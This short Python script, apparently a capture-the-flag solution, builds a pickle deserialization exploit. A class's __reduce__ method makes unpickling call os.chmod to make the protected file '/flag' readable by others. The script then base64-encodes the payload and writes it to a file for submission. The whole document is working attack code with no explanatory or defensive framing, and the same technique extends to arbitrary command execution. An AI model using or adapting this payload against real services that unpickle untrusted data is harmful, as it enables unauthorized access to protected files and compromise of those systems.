import os
import pickle
import stat
import base64

class G:
    def __reduce__(self):
        return (os.chmod, ("/flag",stat.S_IROTH),)

payload = pickle.dumps(G())
payload = base64.b64encode(payload)
payload = payload.decode("ascii")
print(f"b64-encoded payload: {payload}")

with open("payload", "w") as f:
    f.write(payload)